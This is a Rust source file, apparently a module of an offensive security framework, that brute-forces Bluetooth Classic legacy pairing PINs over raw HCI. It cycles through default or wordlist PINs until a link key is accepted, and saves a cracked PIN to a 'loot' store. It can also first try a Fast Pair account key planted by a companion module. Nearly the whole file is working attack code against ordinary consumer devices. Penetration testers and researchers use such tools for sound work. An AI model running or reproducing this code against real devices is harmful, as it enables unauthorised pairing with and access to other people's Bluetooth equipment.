//! Classic legacy PIN bruteforce (dictionary attack over pairing).
//!
//! If `wpair` previously planted a Fast Pair account key on the same BDADDR
//! the operator can set `setg pin_candidate <hex>` to test that key against
//! the Classic legacy PIN slot first — the planted key often reads through
//! unchanged when the controller's persistent key store is shared across
//! transports (CTKD-adjacent scenarios).

use anyhow::Result;

use crate::module::{ModuleCtx, ModuleOutcome};
use crate::module_info::{ModuleInfo, ModuleRank};

pub(crate) fn info() -> ModuleInfo {
    ModuleInfo {
        name: "Classic Legacy PIN Bruteforce".to_string(),
        description: "Dictionary attack against Bluetooth Classic legacy pairing: opens an ACL \
                      link, answers each PIN_Code_Request with the next candidate from the \
                      wordlist (setg pin_wordlist=/path, default 4-6 digit PINs) and watches \
                      for Link_Key_Notification (accepted) vs Authentication_Failure. Devices \
                      that still use legacy pairing with weak PINs fall completely. If wpair \
                      previously planted a Fast Pair account key on this target, set \
                      `setg pin_candidate <hex>` to test it before going to dictionary. \
                      Requires Linux + root (raw HCI)."
            .to_string(),
        authors: vec!["rustsploit contributors".to_string()],
        references: vec![],
        disclosure_date: None,
        rank: ModuleRank::Great,
        default_port: None,
    }
}

/// Default PIN candidates: classic headsets and accessories ship these.
#[cfg(all(feature = "bluetooth", target_os = "linux"))]
const DEFAULT_PINS: &[&str] = &[
    "0000", "1111", "1234", "8888", "9999", "12345", "123456", "000000", "2580", "1122",
];

#[cfg(all(feature = "bluetooth", target_os = "linux"))]
pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    use std::time::Duration;

    use crate::bluetooth::hci::{self, HciSocket};
    use crate::module::{Finding, FindingKind};

    crate::bluetooth::warn_no_fanout_once("classic_pin");
    let mut outcome = ModuleOutcome::ok();

    let target = crate::bluetooth::resolve_target_mac(ctx).ok_or_else(|| {
        anyhow::anyhow!("no target — 'setg target_mac <MAC>' (run classic_scan first)")
    })?;
    const MAX_WORDLIST_BYTES: usize = 64 * 1024 * 1024;
    let pins: Vec<String> = match crate::tenant::resolve()
        .global_options()
        .get("pin_wordlist")
        .await
        .map(|v| v.trim().to_string())
        .filter(|v| !v.is_empty())
    {
        Some(path) => {
            let mut file = tokio::fs::File::open(&path)
                .await
                .map_err(|e| anyhow::anyhow!("opening wordlist {path}: {e}"))?;
            let bytes = crate::utils::safe_io::read_async_capped(&mut file, MAX_WORDLIST_BYTES)
                .await
                .map_err(|e| anyhow::anyhow!("reading wordlist {path}: {e}"))?;
            let raw = String::from_utf8(bytes)
                .map_err(|e| anyhow::anyhow!("wordlist {path} is not valid UTF-8: {e}"))?;
            raw.lines()
                .map(str::trim)
                .filter(|l| !l.is_empty() && l.len() <= 16)
                .map(str::to_string)
                .collect()
        }
        None => DEFAULT_PINS.iter().map(|s| s.to_string()).collect(),
    };

    // If wpair planted an account key for this target on a previous run, the
    // operator can pre-seed it via `setg pin_candidate <hex>` to test it first.
    let mut pins = pins;
    let mut seeded_pin = false;
    let preseed_candidate = match crate::tenant::resolve()
        .global_options()
        .get("pin_candidate")
        .await
        .map(|v| v.trim().to_string())
        .filter(|v| !v.is_empty())
    {
        Some(c) => Some(c),
        None => {
            let target_mac = target.clone();
            match tokio::task::spawn_blocking(move || {
                crate::bluetooth::inventory::lookup_account_key(&target_mac)
            })
            .await
            {
                Ok(Ok(opt)) => opt,
                Ok(Err(e)) => {
                    tracing::debug!("account key lookup failed for {target}: {e:#}");
                    None
                }
                Err(e) => {
                    tracing::debug!("account key lookup task failed for {target}: {e}");
                    None
                }
            }
        }
    };
    if let Some(candidate) = preseed_candidate {
        // Never print the pre-seeded key material.
        crate::mprintln!("[*] Pre-seeding pin_candidate from inventory/options (value redacted).");
        seeded_pin = true;
        pins.insert(0, candidate);
    }

    let mut wire = crate::bluetooth::parse_mac(&target)?;
    wire.reverse();
    let adapter_idx = u16::try_from(crate::bluetooth::adapter::adapter_index())
        .map_err(|e| anyhow::anyhow!("bluetooth adapter index out of range: {e}"))?;
    let mut sock = HciSocket::open(adapter_idx, hci::HCI_CHANNEL_RAW)?;

    crate::mprintln!(
        "[*] Legacy pairing attack on {target} with {} candidate PINs.",
        pins.len()
    );
    let mut found: Option<String> = None;
    for (i, pin) in pins.iter().enumerate() {
        if ctx.is_cancelled() {
            crate::meprintln!("[!] cancelled at PIN {i}.");
            break;
        }
        if seeded_pin && i == 0 {
            crate::mprintln!(
                "  [*] ({}/{}) trying pre-seeded pin_candidate (redacted)",
                i + 1,
                pins.len()
            );
        } else {
            crate::mprintln!("  [*] ({}/{}) trying PIN '{}'", i + 1, pins.len(), pin);
        }
        let conn = match sock.create_connection(&wire, 0x0008) {
            Ok(c) => c,
            Err(e) => {
                crate::meprintln!("  [!] connect failed: {e:#} — retrying next PIN.");
                continue;
            }
        };
        if let Err(e) = sock.authentication_requested(conn.handle) {
            crate::meprintln!("  [!] auth request failed: {e:#}");
            if let Err(disc) = sock.disconnect(conn.handle) {
                tracing::debug!("disconnect after failed auth: {disc:#}");
            }
            continue;
        }

        // Drive the exchange until a link key (success) or auth failure.
        // A timeout/read error on ONE pin is inconclusive for that pin —
        // it must never abort the rest of the dictionary.
        let deadline = std::time::Instant::now() + Duration::from_secs(15);
        let mut status: Option<u8> = None;
        let mut key_arrived = false;
        let mut exchange_error: Option<String> = None;
        while status.is_none() && !key_arrived {
            if ctx.is_cancelled() {
                break;
            }
            let remaining = match deadline.checked_duration_since(std::time::Instant::now()) {
                Some(r) => r,
                None => {
                    exchange_error =
                        Some("pairing exchange timed out — inconclusive for this PIN".to_string());
                    break;
                }
            };
            let ev = match sock.read_event(remaining) {
                Ok(ev) => ev,
                Err(e) => {
                    exchange_error = Some(format!("read_event failed (inconclusive): {e:#}"));
                    break;
                }
            };
            if hci::HciSocket::is_pin_code_req(&ev, &wire) {
                if let Err(e) = sock.pin_code_reply(&wire, pin) {
                    exchange_error = Some(format!("pin_code_reply failed: {e:#}"));
                    break;
                }
            } else if hci::HciSocket::is_io_cap_req(&ev, &wire) {
                // Legacy PIN path can still get an IO-cap req on dual stacks.
                if let Err(e) = sock.io_capability_reply(&wire, 0x02) {
                    exchange_error = Some(format!("io_capability_reply failed: {e:#}"));
                    break;
                }
            } else if ev.code == 0x18 {
                match HciSocket::parse_link_key_notification(&ev) {
                    Ok((addr, key, _kt)) => {
                        if addr == wire {
                            let prefix: String =
                                crate::bluetooth::hex(&key).chars().take(16).collect();
                            crate::mprintln!("[+] Link key accepted: {prefix} …");
                            key_arrived = true;
                        }
                    }
                    Err(e) => {
                        tracing::debug!("ignoring malformed Link_Key_Notification event: {e:#}");
                    }
                }
            } else if let Some(s) = HciSocket::is_auth_complete(&ev) {
                status = Some(s);
            }
        }

        if let Some(err) = &exchange_error {
            crate::meprintln!(
                "  [!] PIN attempt {} inconclusive: {} — continuing dictionary.",
                i + 1,
                err
            );
        }

        if key_arrived {
            crate::mprintln!("[+] PIN FOUND: '{pin}' — {target} legacy pairing broken.");
            found = Some(pin.to_string());
            outcome.findings.push(Finding {
                target: target.clone(),
                kind: FindingKind::Credential,
                message: format!("classic legacy PIN: {pin} (mac={target})"),
                data: Some(serde_json::json!({"mac": target, "pin": pin})),
            });
            match crate::loot::store_loot(
                &target,
                "bluetooth_pin",
                "Bluetooth Classic legacy pairing PIN",
                pin.as_bytes(),
                "creds/bluetooth/classic_pin",
            )
            .await
            {
                Some(id) => crate::mprintln!("[*] PIN stored to loot ({id})."),
                None => crate::meprintln!("[!] Failed to persist PIN to loot."),
            }
        }
        if let Err(e) = sock.disconnect(conn.handle) {
            tracing::debug!("disconnect failed: {e:#}");
        }
        if found.is_some() {
            break;
        }
    }

    if found.is_none() {
        crate::mprintln!("[-] No PIN accepted — target uses SSP or a strong PIN.");
    }
    Ok(outcome)
}

#[cfg(not(all(feature = "bluetooth", target_os = "linux")))]
pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    tracing::trace!(
        "classic_pin unavailable without bluetooth feature on Linux (target {:?})",
        ctx.target
    );
    anyhow::bail!(
        "classic_pin requires the `bluetooth` feature on Linux with root/CAP_NET_RAW (raw HCI)."
    )
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "bluetooth/classic_pin",
    native,
    radio
);
